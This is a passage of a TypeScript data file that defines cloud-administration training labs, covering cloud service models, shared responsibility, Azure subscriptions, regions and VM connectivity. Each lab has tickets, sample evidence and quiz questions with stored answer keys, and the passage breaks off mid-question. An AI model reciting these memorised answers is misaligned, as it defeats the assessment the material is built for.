import type { ScenarioProject } from "../types";

/** Scenario labs of the cloud-administration path. */
export const scenarioProjects: ScenarioProject[] = [
  {
    path: "cloud-administration",
    module: "what-is-cloud-computing",
    slug: "explain-the-cloud-to-the-board",
    ticket: {
      id: "REQ-3001",
      title: "Explain the Cloud to the Board",
      priority: "Normal",
      from: "Hannah Brooks, Operations Director",
      request:
        "The board keeps saying \"move to the cloud\" but nobody can say what we would actually buy. Can you explain the service models using systems we already run, and tell me which model fits each one? I need your answers before Thursday's board pack goes out.",
      requirements: [
        "Use the evidence on this page: Hannah's note, the system inventory, the sale-day traffic figures and the test VM listing.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Hannah's note",
        kind: "email",
        body:
          "Subject: What are we actually buying?\n\nHi,\nTwo board members want us \"in the cloud by spring\". One thinks that means buying a new data centre, another thinks everything gets cheaper automatically. We are a small retailer: our web shop gets ten times its normal traffic on sale days, our payroll must stay in the UK on a server we control, and our finance team already uses a hosted email service. Please help me explain what each option really means.\nThanks, Hannah",
      },
      {
        id: "inventory",
        title: "Systems the company runs today",
        kind: "table",
        body:
          "System | How it runs today | Who maintains it\nStaff email | Hosted web application, staff sign in with a browser | The vendor; IT only adds and removes users\nWeb shop code | Node.js app on a server in the back office | IT patches the server and the runtime\nOld stock-control program | Windows Server virtual machine with a vendor installer | IT patches the OS and the app\nPayroll | Database and app on a server in the back office | IT",
      },
      {
        id: "traffic",
        title: "Web shop traffic last year",
        kind: "table",
        body:
          "Period | Servers needed to cope\nNormal weeks | 2\nBlack Friday week | 20\nBoxing Day sale | 20\nServers bought for the peak | 20, running all year",
      },
      {
        id: "vmlist",
        title: "A test resource found running",
        kind: "log",
        body:
          "$ az vm list --show-details --query \"[].{name:name, state:powerState}\" --output table\n\nName          State\n------------  -----------\nvm-sale-test  VM stopped\n\nIT shut it down from inside Windows after the sale test last month. Nobody has deleted it.",
      },
    ],
    parts: [
      {
        id: "meaning",
        kind: "single",
        lesson: 1,
        prompt: "One board member thinks \"moving to the cloud\" means buying a new data centre. Which description is right?",
        options: [
          { id: "a", label: "Renting computing resources over the internet from a provider and paying for what you use, instead of buying and running the hardware." },
          { id: "b", label: "Building a bigger data centre of our own and calling it the cloud." },
          { id: "c", label: "Buying a single product from one vendor that stores all our files." },
          { id: "d", label: "Moving our servers to a different room." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: cloud computing means renting resources such as servers, storage and networking over the internet and paying for what you use. The provider runs the data centres. \"The cloud\" is not a place or a single product.",
      },
      {
        id: "characteristics",
        kind: "multi",
        lesson: 1,
        prompt: "Which of these are among the five essential characteristics Hannah can quote to the board? Choose all that apply.",
        options: [
          { id: "ondemand", label: "On-demand self-service: we create resources ourselves in minutes" },
          { id: "elastic", label: "Rapid elasticity: capacity grows and shrinks to match demand" },
          { id: "measured", label: "Measured service: usage is metered and billed" },
          { id: "fixed", label: "A fixed monthly price whatever we use" },
          { id: "po", label: "A purchase order and several weeks' wait for each new server" },
        ],
        answer: ["ondemand", "elastic", "measured"],
        explanation:
          "Lesson 1: the NIST characteristics include on-demand self-service, rapid elasticity and measured service (plus broad network access and resource pooling). Weeks of waiting for hardware is the on-premises way, and cloud billing follows usage rather than a fixed fee.",
      },
      {
        id: "models",
        kind: "table",
        lesson: 2,
        prompt: "Classify each system by the service model that matches how it would run in the cloud.",
        columns: ["System", "Service model"],
        rows: [
          { id: "email", label: "Staff email (hosted web application)", cells: [{ id: "email", column: "Service model" }] },
          { id: "shop", label: "Web shop code (a Node.js app; IT only needs to upload it)", cells: [{ id: "shop", column: "Service model" }] },
          { id: "stock", label: "Old stock-control program (Windows Server VM with a vendor installer)", cells: [{ id: "stock", column: "Service model" }] },
        ],
        options: [
          { id: "iaas", label: "IaaS: we manage the OS and everything above it" },
          { id: "paas", label: "PaaS: we deploy code or data on a platform the provider runs" },
          { id: "saas", label: "SaaS: we only manage users and settings" },
        ],
        answer: { email: "saas", shop: "paas", stock: "iaas" },
        explanation:
          "Lesson 2: if you just sign in and use it, it is SaaS; if you only upload code or data, it is PaaS (like Azure App Service); if you must patch the operating system, it is IaaS (like Azure Virtual Machines or Amazon EC2). The stock program needs its own Windows Server, so it stays IaaS.",
      },
      {
        id: "responsibility",
        kind: "single",
        lesson: 2,
        prompt: "If the web shop moves from its own server to a PaaS service such as Azure App Service, what does IT stop doing?",
        options: [
          { id: "a", label: "Patching the operating system and runtime: the provider manages those, and IT deploys the code and manages the data." },
          { id: "b", label: "Managing anything at all, including who may sign in and what data is stored." },
          { id: "c", label: "Writing the application code." },
          { id: "d", label: "Nothing: PaaS means IT still patches the OS in the provider's data centre." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: in PaaS the provider also manages the operating system and runtime, and you manage your application and data. Moving up the stack never removes your responsibility for access and data.",
      },
      {
        id: "deployment",
        kind: "single",
        lesson: 3,
        prompt: "Payroll stays on a UK server the company controls, while the web shop moves to Azure and staff keep one set of sign-ins for both. What is that arrangement called?",
        options: [
          { id: "a", label: "Hybrid cloud: on-premises and public cloud used together over a connection between them." },
          { id: "b", label: "Public cloud, because part of it is in Azure." },
          { id: "c", label: "Multi-cloud, because there are two places." },
          { id: "d", label: "Private cloud, because payroll is private." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: hybrid cloud is a connected mix of on-premises and public cloud, often because data must stay in a country or building. Multi-cloud means using more than one public provider, and hybrid designs need a network link between the sites.",
      },
      {
        id: "economics",
        kind: "table",
        lesson: 4,
        prompt: "Use the traffic table. Match each statement to the idea it describes.",
        columns: ["Statement", "Idea"],
        rows: [
          { id: "peak", label: "Buying 20 servers up front for Black Friday and leaving most idle the rest of the year", cells: [{ id: "peak", column: "Idea" }] },
          { id: "auto", label: "Adding servers automatically for the sale and removing them afterwards", cells: [{ id: "auto", column: "Idea" }] },
          { id: "bigger", label: "Giving one existing server more CPU and memory", cells: [{ id: "bigger", column: "Idea" }] },
        ],
        options: [
          { id: "capex", label: "Capital expenditure (CapEx) on assets bought up front" },
          { id: "elasticity", label: "Elasticity: automatic scaling out and back in" },
          { id: "up", label: "Vertical scaling (scale up)" },
          { id: "payg", label: "Pay-as-you-go billing" },
        ],
        answer: { peak: "capex", auto: "elasticity", bigger: "up" },
        explanation:
          "Lesson 4: CapEx is money spent up front on assets sized for the busiest day, elasticity is scaling automatically in both directions so you stop paying for idle capacity, and scale up gives one machine more CPU or memory (scale out adds machines).",
      },
      {
        id: "cost",
        kind: "single",
        lesson: 4,
        prompt: "A board member says cloud is automatically cheaper. The test VM was only shut down from inside Windows and still exists. What is the right advice?",
        options: [
          { id: "a", label: "Cloud is not automatically cheaper. A VM shut down from inside the OS is still billed for compute, so deallocate or delete forgotten resources." },
          { id: "b", label: "Nothing to worry about: a stopped VM costs nothing in any state." },
          { id: "c", label: "Cloud is always cheaper than owned hardware, even for steady workloads that run around the clock." },
          { id: "d", label: "Buy a reserved server so the bill is fixed." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: savings are not automatic, and steady workloads can cost more than owned hardware. In Azure a VM stopped from inside the OS is still billed for compute, so deallocate it (az vm deallocate) or delete it when it is no longer needed.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "shared-responsibility-and-cloud-security-basics",
    slug: "map-who-secures-what",
    ticket: {
      id: "REQ-3002",
      title: "Map Who Secures What",
      priority: "Normal",
      from: "Priya Nair, Compliance Lead",
      request:
        "Our auditors want to know which security tasks stay with us once we move to the cloud. Please map who is responsible for a virtual machine, a managed database and SaaS email, and flag the tasks people commonly forget. I need it for the audit file on Friday.",
      requirements: [
        "Use the evidence on this page: Priya's note, the review findings, the database firewall listing and the region list.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Priya's note",
        kind: "email",
        body:
          "Subject: Audit question on cloud security\n\nHi,\nA customer asked who is responsible if our database is breached, and our auditors want the answer in writing. We plan to run the stock-control app on an Azure virtual machine, move the order database to Azure SQL Database, and keep staff email on a hosted mail service. Customer data must stay in the European Union. Please show where the responsibility line sits for each, and which duties never move to Microsoft.\nThanks, Priya",
      },
      {
        id: "findings",
        title: "Findings from the first cloud review",
        kind: "table",
        body:
          "Finding | Where\nGuest operating system on the VM has not been patched for four months | VM vm-stock-01\nA former contractor's account is still active and holds a role | Subscription\nStorage container allows public blob access | Storage account stdemo001\nMicrosoft's data centre badge-access logs were not reviewed | Provider facility\nThe order database firewall allows every address | Azure SQL server sql-orders-001",
      },
      {
        id: "firewall",
        title: "Database firewall rules",
        kind: "log",
        body:
          "$ az sql server firewall-rule list --resource-group rg-orders --server sql-orders-001 --output table\n\nName        StartIpAddress  EndIpAddress\n----------  --------------  ---------------\nAllowAll    0.0.0.0         255.255.255.255\nOfficeOnly  203.0.113.0     203.0.113.255",
      },
      {
        id: "regions",
        title: "Where resources were created",
        kind: "table",
        body:
          "Resource | Region\nvm-stock-01 | West Europe\nsql-orders-001 | West Europe\nBackup vault for the order database | East US\nApproved regions in the data policy | West Europe, North Europe",
      },
    ],
    parts: [
      {
        id: "meaning",
        kind: "single",
        lesson: 1,
        prompt: "A customer asks whether Microsoft is responsible if their storage container is public and data leaks. Which answer is right?",
        options: [
          { id: "a", label: "Microsoft secures the storage service, but making the container public was the customer's setting, so finding and fixing it is the customer's job." },
          { id: "b", label: "Microsoft is responsible, because everything in the cloud is secured by the provider." },
          { id: "c", label: "Nobody is responsible, because the data was stored in the cloud." },
          { id: "d", label: "Only the auditors are responsible for checking it." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the provider secures the cloud itself (security of the cloud), the customer secures what they put on it and how it is configured (security in the cloud). A secure platform can still host an insecure configuration.",
      },
      {
        id: "provider",
        kind: "multi",
        lesson: 2,
        prompt: "Which of these does the provider always secure, whichever service you buy? Choose all that apply.",
        options: [
          { id: "dc", label: "Physical data centres: building access, power and cooling" },
          { id: "hw", label: "Physical hosts, storage and network hardware" },
          { id: "hyper", label: "The virtualisation layer (hypervisor) that separates customers" },
          { id: "guest", label: "Patching the guest operating system inside your virtual machine" },
          { id: "data", label: "Deciding who may read your data" },
        ],
        answer: ["dc", "hw", "hyper"],
        explanation:
          "Lesson 2: buildings, hardware, the physical network and the hypervisor are always the provider's duty, proved by audit reports such as ISO/IEC 27001 and SOC 2. The guest OS on a VM and access to your data are yours.",
      },
      {
        id: "forgotten",
        kind: "multi",
        lesson: 3,
        prompt: "Looking at the review findings, which findings are duties that always stay with the customer? Choose all that apply.",
        options: [
          { id: "contractor", label: "A former contractor's account is still active and holds a role (identities and access)" },
          { id: "public", label: "The storage container allows public blob access (configuration and data)" },
          { id: "badge", label: "The data centre badge-access logs were not reviewed (physical security)" },
          { id: "firewall", label: "The order database firewall allows every address (configuration)" },
        ],
        answer: ["contractor", "public", "firewall"],
        explanation:
          "Lesson 3: data, identities and access, devices and configuration never move to the provider. Data centre badge access is the provider's physical security, proved through its audit reports.",
      },
      {
        id: "line",
        kind: "table",
        lesson: 4,
        prompt: "Decide who patches what. Pick who is responsible for each task.",
        columns: ["Task", "Responsible"],
        rows: [
          { id: "guestos", label: "Patching the guest operating system on the virtual machine", cells: [{ id: "guestos", column: "Responsible" }] },
          { id: "engine", label: "Patching the database engine of Azure SQL Database", cells: [{ id: "engine", column: "Responsible" }] },
          { id: "mfa", label: "Requiring MFA for staff signing in to the hosted email service", cells: [{ id: "mfa", column: "Responsible" }] },
        ],
        options: [
          { id: "customer", label: "The customer" },
          { id: "provider", label: "The provider" },
          { id: "nobody", label: "Nobody: the task does not apply in the cloud" },
        ],
        answer: { guestos: "customer", engine: "provider", mfa: "customer" },
        explanation:
          "Lesson 4: on IaaS the customer patches the guest OS. In PaaS the provider patches the engine. In SaaS the provider runs the application but you manage users, sign-in policies and sharing, so MFA is yours.",
      },
      {
        id: "dbfirewall",
        kind: "single",
        lesson: 4,
        prompt: "Look at the database firewall listing. Why is the AllowAll rule a problem, even though the database is a managed service?",
        options: [
          { id: "a", label: "It lets every address connect. Firewall rules are the customer's duty even on a managed database, so the rule should be removed or narrowed." },
          { id: "b", label: "It is fine: Microsoft manages the database, so Microsoft decides who may connect." },
          { id: "c", label: "It is a problem only because the rule name is too long." },
          { id: "d", label: "Microsoft will automatically replace it with a safe rule." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: in PaaS you still control who can connect, the firewall rules and the data. A rule from 0.0.0.0 to 255.255.255.255 is a sign of a duty that was missed. Skipping the firewall because \"it is managed\" is a common mistake.",
      },
      {
        id: "region",
        kind: "single",
        lesson: 5,
        prompt: "Customer data must stay in the European Union. Which finding breaks that rule, and what is the right fix?",
        options: [
          { id: "a", label: "The backup vault in East US. Move backups to an approved EU region and use Azure Policy to block other regions." },
          { id: "b", label: "The VM in West Europe. Move it to East US." },
          { id: "c", label: "There is no problem, because Microsoft is certified and so we are compliant." },
          { id: "d", label: "The SQL server in West Europe. Delete it." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: backups and replicas can sit in other regions, so check them. A certified provider does not make your workload compliant, and Azure Policy can deny or flag resources created outside approved regions.",
      },
      {
        id: "evidence",
        kind: "order",
        lesson: 2,
        prompt: "An auditor asks you to prove the data centre is physically secure. Put the steps in a sensible order.",
        items: [
          { id: "report", label: "Download the current audit reports from the Service Trust Portal" },
          { id: "date", label: "Check the report's period is current" },
          { id: "keep", label: "File the reports with your own evidence for the audit" },
          { id: "ask", label: "Note which duties the reports do not cover, which stay with you" },
        ],
        answer: ["report", "date", "ask", "keep"],
        explanation:
          "Lesson 2: you cannot visit the data centre, so you rely on audit reports, check they are current (reports cover a period), and keep them with your evidence. Lesson 5 adds that the provider's certification covers only its part of the model.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "cloud-accounts-tenants-and-subscriptions",
    slug: "set-up-the-first-subscriptions",
    ticket: {
      id: "REQ-3003",
      title: "Set Up the First Subscriptions",
      priority: "Normal",
      from: "Marcus Webb, IT Manager",
      request:
        "We are starting in the cloud. How many subscriptions should we have, and how do we stop one person owning everything? Please settle the layout and the first-day security steps so I can approve them before anyone builds anything.",
      requirements: [
        "Use the evidence on this page: Marcus's note, the proposed layout and the role assignment listing.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: Starting in the cloud\n\nHi,\nWe already use Microsoft 365 for email. Next month we want to run the company website and a stock-control app on Azure, and developers will build a new version of both. I want production kept safe from developer mistakes, rules like approved regions applied once rather than by hand, and the first administrator account protected. Our finance team wants to see what each environment costs.\nThanks, Marcus",
      },
      {
        id: "layout",
        title: "Proposed layout from the first draft",
        kind: "table",
        body:
          "Item | Detail\nTenant | The company's existing Microsoft Entra tenant (from Microsoft 365)\nSubscriptions | sub-everything (production and development together)\nDeveloper access | Contributor on sub-everything\nPolicy | Applied by hand on each resource",
      },
      {
        id: "roles",
        title: "Role assignments on the subscription",
        kind: "log",
        body:
          "$ az role assignment list --scope \"/subscriptions/<subscription-id>\" --output table\n\nPrincipal              Role           Scope\n---------------------  -------------  -------------------------\nowner@example.com      Owner          /subscriptions/<id>\ndev-team               Contributor    /subscriptions/<id>\nex-contractor          Contributor    /subscriptions/<id>",
      },
    ],
    parts: [
      {
        id: "tenant",
        kind: "single",
        lesson: 1,
        prompt: "The company already uses Microsoft 365. What should the new Azure subscription do about the tenant?",
        options: [
          { id: "a", label: "Attach to the existing tenant, so staff sign in with the accounts they already have." },
          { id: "b", label: "Create a new tenant for the Azure project, so it is kept separate." },
          { id: "c", label: "Skip the tenant: a subscription does not need one." },
          { id: "d", label: "Use one tenant per developer." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a company that already uses Microsoft 365 already has a tenant, and its Azure subscription attaches to that same tenant. Creating a new tenant per project splits identities and adds admin work.",
      },
      {
        id: "terms",
        kind: "table",
        lesson: 1,
        prompt: "Match each thing to where it lives in Azure.",
        columns: ["Thing", "Lives in"],
        rows: [
          { id: "users", label: "The company's user accounts and groups", cells: [{ id: "users", column: "Lives in" }] },
          { id: "vms", label: "A virtual machine and its bill", cells: [{ id: "vms", column: "Lives in" }] },
          { id: "policy", label: "A rule applied to many subscriptions at once", cells: [{ id: "policy", column: "Lives in" }] },
        ],
        options: [
          { id: "tenant", label: "The tenant (Microsoft Entra ID)" },
          { id: "sub", label: "A subscription" },
          { id: "mg", label: "A management group" },
        ],
        answer: { users: "tenant", vms: "sub", policy: "mg" },
        explanation:
          "Lessons 1 and 2: the tenant holds identities, a subscription holds resources and is the billing unit, and a management group sits above subscriptions so policy and role assignments flow down to all of them.",
      },
      {
        id: "split",
        kind: "single",
        lesson: 4,
        prompt: "Look at the proposed layout. What is the main problem with one subscription for production and development together?",
        options: [
          { id: "a", label: "A developer mistake or a compromised developer credential can reach production, and the cost of each environment cannot be separated." },
          { id: "b", label: "Azure allows only one resource per subscription." },
          { id: "c", label: "A subscription cannot be billed." },
          { id: "d", label: "There is no problem: more subscriptions only add cost." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: separate subscriptions limit the blast radius, let developers have broad rights in development and read-only rights in production, and give each environment its own bill.",
      },
      {
        id: "reasons",
        kind: "multi",
        lesson: 4,
        prompt: "Which reasons does Marcus's note give for splitting environments into separate subscriptions? Choose all that apply.",
        options: [
          { id: "blast", label: "Keep production safe from developer mistakes (blast radius and access control)" },
          { id: "cost", label: "See what each environment costs (cost tracking)" },
          { id: "tenants", label: "Give every environment its own tenant" },
          { id: "faster", label: "Make virtual machines run faster" },
        ],
        answer: ["blast", "cost"],
        explanation:
          "Lesson 4: the benefits of separate subscriptions are blast radius, access control, cost tracking, service limits and compliance. They do not need extra tenants and do not change how fast resources run.",
      },
      {
        id: "hierarchy",
        kind: "order",
        lesson: 2,
        prompt: "Put the Azure hierarchy in order, from the top down.",
        items: [
          { id: "resources", label: "Resources" },
          { id: "mg", label: "Management groups" },
          { id: "rg", label: "Resource groups" },
          { id: "sub", label: "Subscriptions" },
        ],
        answer: ["mg", "sub", "rg", "resources"],
        explanation:
          "Lesson 2: management groups contain subscriptions, which contain resource groups, which contain resources. Settings are inherited downwards.",
      },
      {
        id: "mg",
        kind: "single",
        lesson: 2,
        prompt: "Marcus wants the approved-regions rule applied once, to production. What is the best design?",
        options: [
          { id: "a", label: "Put the production subscriptions in a management group such as mg-prod and assign the Azure Policy there, so every subscription below inherits it." },
          { id: "b", label: "Assign the policy by hand on every resource." },
          { id: "c", label: "Assign broad roles at the root management group so everyone can fix it." },
          { id: "d", label: "Build a deep hierarchy of six levels to be safe." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a policy assigned to a management group flows down to every subscription beneath it. Keep the hierarchy as flat as the organisation allows, and avoid broad roles at the root.",
      },
      {
        id: "secure",
        kind: "multi",
        lesson: 5,
        prompt: "Looking at the role listing and Marcus's request, which first-day steps are right? Choose all that apply.",
        options: [
          { id: "mfa", label: "Require MFA for every administrator, including the first one" },
          { id: "breakglass", label: "Create at least two cloud-only emergency access accounts, protect them and monitor their use" },
          { id: "contractor", label: "Remove the former contractor's Contributor role, since it should not still be assigned" },
          { id: "daily", label: "Use the Global Administrator account for daily work, because it is the most convenient" },
          { id: "personal", label: "Register the account to one person's personal email so there is a single owner" },
        ],
        answer: ["mfa", "breakglass", "contractor"],
        explanation:
          "Lesson 5: require MFA for every administrator, keep at least two emergency access accounts, and give day-to-day admins the narrowest role that fits. Using Global Administrator daily or registering the account to one personal email are the mistakes the lesson warns about, and the role assignment list is how you spot leftover access.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "regions-and-availability-zones",
    slug: "choose-a-region-for-a-new-app",
    ticket: {
      id: "REQ-3004",
      title: "Choose a Region for a New App",
      priority: "Normal",
      from: "Olivia Grant, Head of E-commerce",
      request:
        "We are launching a shop for UK and Irish customers. Where should we host it, and what happens if a data centre goes down? Please recommend a region and a layout, and write down the trade-offs so I can take them to the board.",
      requirements: [
        "Customer data must stay in the UK or EU.",
        "The shop must survive one data centre failing.",
        "Low latency for UK customers.",
        "Document the trade-offs.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Olivia's note",
        kind: "email",
        body:
          "Subject: The new shop\n\nHi,\nAlmost all our customers are in the UK, with some in Ireland. Our legal adviser says customer data has to stay in the UK or the EU. The shop is a web app on virtual machines with a database, and product photos that rarely change. If one data centre fails on a sale day we cannot be offline. We could live with a few hours of downtime if a whole region were lost, but not with losing orders from the last few minutes.\nThanks, Olivia",
      },
      {
        id: "regions",
        title: "Candidate regions",
        kind: "table",
        body:
          "Region | Short name | Location | Region pair\nUK South | uksouth | London | ukwest\nNorth Europe | northeurope | Ireland | westeurope\nWest Europe | westeurope | Netherlands | northeurope\nEast US | eastus | Virginia, United States | westus",
      },
      {
        id: "draft",
        title: "First draft layout",
        kind: "log",
        body:
          "Region: eastus (the portal default, left unchanged)\nWeb tier: vm-web-1 and vm-web-2, both in zone 1\nDatabase: one server in zone 1\nProduct photos: served from storage in the same region\nRecovery: none planned",
      },
    ],
    parts: [
      {
        id: "residency",
        kind: "multi",
        lesson: 4,
        prompt: "Which candidate regions meet the rule that customer data stays in the UK or the EU? Choose all that apply.",
        options: [
          { id: "uksouth", label: "uksouth (London)" },
          { id: "northeurope", label: "northeurope (Ireland)" },
          { id: "westeurope", label: "westeurope (Netherlands)" },
          { id: "eastus", label: "eastus (Virginia, United States)" },
        ],
        answer: ["uksouth", "northeurope", "westeurope"],
        explanation:
          "Lesson 4: data residency means keeping data in a stated place, and you read the requirement exactly. London, Ireland and the Netherlands are in the UK or EU. Virginia is not, so eastus is out however convenient the default is.",
      },
      {
        id: "default",
        kind: "single",
        lesson: 1,
        prompt: "The first draft uses eastus because it was the portal default. What is wrong with that?",
        options: [
          { id: "a", label: "The default was never checked against the requirements. Choose the region on purpose, because a deployed resource stays where it is created." },
          { id: "b", label: "Nothing. The portal always picks the best region for the customer." },
          { id: "c", label: "Regions cannot be chosen in the portal, only in the CLI." },
          { id: "d", label: "Every region has exactly the same services, so it does not matter." },
        ],
        answer: "a",
        explanation:
          "Lesson 1 and lesson 4: a common mistake is leaving the default region unchecked. A regional resource lives in one region, and moving it later usually means rebuilding it, so pick early.",
      },
      {
        id: "factors",
        kind: "multi",
        lesson: 4,
        prompt: "Which factors should decide the primary region for this shop? Choose all that apply.",
        options: [
          { id: "latency", label: "Latency: distance to the UK customers" },
          { id: "law", label: "Law: where the data is allowed to live" },
          { id: "cost", label: "Cost: prices differ by region, and moving data between regions is charged" },
          { id: "services", label: "Service availability: the VM sizes and services needed must exist there" },
          { id: "alpha", label: "Which region name comes first in the alphabet" },
        ],
        answer: ["latency", "law", "cost", "services"],
        explanation:
          "Lesson 4: choosing a region is a trade-off between closeness to users, cost, services offered and where the law lets data live. The alphabet plays no part.",
      },
      {
        id: "primary",
        kind: "single",
        lesson: 4,
        prompt: "Which region is the best primary choice for mostly UK customers whose data must stay in the UK or EU?",
        options: [
          { id: "uksouth", label: "uksouth (London)" },
          { id: "eastus", label: "eastus (Virginia)" },
          { id: "northeurope", label: "northeurope (Ireland)" },
          { id: "westeurope", label: "westeurope (Netherlands)" },
        ],
        answer: "uksouth",
        explanation:
          "Lesson 4: the same case study picks uksouth for the lowest latency to UK users while meeting the residency rule. The EU regions also meet the rule, but they are further from most customers. Confirm prices and that the VM sizes you need exist there before you commit.",
      },
      {
        id: "zones",
        kind: "single",
        lesson: 2,
        prompt: "The draft puts both web servers in zone 1. What is the right fix to survive one data centre failing?",
        options: [
          { id: "a", label: "Put one web server in zone 1 and one in zone 2, behind a load balancer, and make the database survive a zone failure too." },
          { id: "b", label: "Keep both in zone 1 and add a third server there." },
          { id: "c", label: "Rely on the region pair to cover a zone failure." },
          { id: "d", label: "Move the web servers to a CDN edge location." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: two copies in the same zone is not high availability. Spread the copies over different zones behind a load balancer, and remember the data layer must survive a zone failure as well.",
      },
      {
        id: "outage",
        kind: "multi",
        lesson: 2,
        prompt: "Zone 1 loses power on a sale day, with the corrected layout in place. Which statements are true? Choose all that apply.",
        options: [
          { id: "traffic", label: "Traffic goes to the web server in zone 2 through the load balancer." },
          { id: "region", label: "The region and the zone 2 data centre keep running, because zones are separate buildings with their own power, cooling and networking." },
          { id: "data", label: "The database must also have a copy outside zone 1, or the shop still goes down." },
          { id: "deleted", label: "Zone redundancy would also bring back data a staff member deleted by mistake." },
        ],
        answer: ["traffic", "region", "data"],
        explanation:
          "Lesson 2: zones are physically separate with their own power, cooling and networking, so the other zone keeps serving. Zones do not protect against deleted data or a bad deployment, which is why that last statement is wrong.",
      },
      {
        id: "dr",
        kind: "single",
        lesson: 3,
        prompt: "Olivia can accept hours of downtime if a whole region is lost. Which statement about disaster recovery is right?",
        options: [
          { id: "a", label: "Zones are inside one region, so recovering from losing a region needs a copy in a second region, such as the paired region ukwest." },
          { id: "b", label: "Zones already cover a whole-region outage, so no second region is needed." },
          { id: "c", label: "The paired region is used automatically, so nothing needs configuring." },
          { id: "d", label: "A recovery plan only needs testing after a real disaster." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: treating zone redundancy as disaster recovery is a common mistake. The pair has some built-in benefits, but you still choose and configure what is copied, and you must test the failover.",
      },
      {
        id: "objectives",
        kind: "table",
        lesson: 3,
        prompt: "Match each of Olivia's needs to the recovery objective that measures it.",
        columns: ["Need", "Objective"],
        rows: [
          { id: "downtime", label: "A few hours of downtime is acceptable", cells: [{ id: "downtime", column: "Objective" }] },
          { id: "orders", label: "Orders from the last few minutes must not be lost", cells: [{ id: "orders", column: "Objective" }] },
        ],
        options: [
          { id: "rto", label: "RTO (recovery time objective)" },
          { id: "rpo", label: "RPO (recovery point objective)" },
        ],
        answer: { downtime: "rto", orders: "rpo" },
        explanation:
          "Lesson 3: the RTO is how long you can be down, and the RPO is how much recent data you can lose, measured in time. The plan should match this business need, because a second region costs more.",
      },
      {
        id: "cdn",
        kind: "table",
        lesson: 5,
        prompt: "The shop will use a content delivery network. For each kind of content, decide whether the edge should cache it.",
        columns: ["Content", "At the edge"],
        rows: [
          { id: "photos", label: "Product photos that rarely change", cells: [{ id: "photos", column: "At the edge" }] },
          { id: "basket", label: "A customer's basket and account page", cells: [{ id: "basket", column: "At the edge" }] },
        ],
        options: [
          { id: "cache", label: "Cache it" },
          { id: "nocache", label: "Do not cache it" },
        ],
        answer: { photos: "cache", basket: "nocache" },
        explanation:
          "Lesson 5: caching suits static content such as images. Pages with personal data should not be cached, or one customer could see another's content. A CDN also does not replace regions and zones, because it holds no second copy of the application.",
      },
      {
        id: "policy",
        kind: "single",
        lesson: 4,
        prompt: "How can the company stop someone creating resources in a region that breaks the residency rule?",
        options: [
          { id: "a", label: "Assign the built-in Azure Policy \"Allowed locations\", listing only the approved regions." },
          { id: "b", label: "Ask everyone to remember the rule." },
          { id: "c", label: "Rename the resource groups after the region." },
          { id: "d", label: "Delete the eastus region from the subscription." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: companies enforce their region choice with policy, and the built-in Allowed locations policy blocks resources in other regions.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "networking-and-linux-essentials-for-cloud",
    slug: "connect-to-a-new-server",
    ticket: {
      id: "INC-3005",
      title: "Connect to a New Server",
      priority: "Normal",
      from: "Jamal Okafor, Developer",
      request:
        "I created a server in the cloud but I cannot get on it. I have an IP address and nothing else. What do I do? Please work out the address, port and tool I need, and tell me how to connect.",
      requirements: [
        "Explain public and private addresses.",
        "Pick SSH or RDP correctly.",
        "Name the port the firewall must allow.",
        "Give a working connection example.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Jamal's message",
        kind: "email",
        body:
          "Subject: Cannot get on my new server\n\nHi,\nI built vm-web-1 in the portal this morning from the Ubuntu image. The portal shows me an address, 10.0.1.4, so I tried to connect to that from my home laptop and it just times out. I also tried remote desktop and it would not open. I am working from home, so I am not on the office network.\nThanks, Jamal",
      },
      {
        id: "show",
        title: "Output of az vm show for vm-web-1",
        kind: "log",
        body:
          '{\n  "name": "vm-web-1",\n  "location": "uksouth",\n  "osProfile": { "adminUsername": "azureuser", "linuxConfiguration": { "disablePasswordAuthentication": true } },\n  "storageProfile": { "imageReference": { "offer": "UbuntuServer" } },\n  "privateIps": "10.0.1.4",\n  "publicIps": "203.0.113.25"\n}',
      },
      {
        id: "nsg",
        title: "Network security group rules for vm-web-1",
        kind: "table",
        body:
          "Priority | Name | Port | Source | Action\n100 | allow-https | 443 | Any | Allow\n65000 | AllowVnetInBound | Any | Virtual network | Allow\n65500 | DenyAllInBound | Any | Any | Deny",
      },
      {
        id: "office",
        title: "Jamal's home address",
        kind: "note",
        body: "Jamal's home connection has the fixed public address 198.51.100.7. (A documentation address, used here as an example.)",
      },
    ],
    parts: [
      {
        id: "address",
        kind: "single",
        lesson: 1,
        prompt: "Jamal tried 10.0.1.4 from his laptop at home. Why does it time out, and which address should he use?",
        options: [
          { id: "a", label: "10.0.1.4 is a private address that only works inside the virtual network. From home he needs the public address, 203.0.113.25." },
          { id: "b", label: "10.0.1.4 is a public address, but the server is switched off." },
          { id: "c", label: "10.0.1.4 is correct; he only needs a faster internet connection." },
          { id: "d", label: "He should use 0.0.0.0, which reaches any server." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: 10.0.0.0/8 is a private range, so 10.0.1.4 is only reachable from inside the network. A public address, or a managed route such as Azure Bastion, is needed from outside.",
      },
      {
        id: "private-ranges",
        kind: "multi",
        lesson: 1,
        prompt: "Which of these addresses are private? Choose all that apply.",
        options: [
          { id: "ten", label: "10.0.1.4" },
          { id: "oneseven", label: "172.16.5.20" },
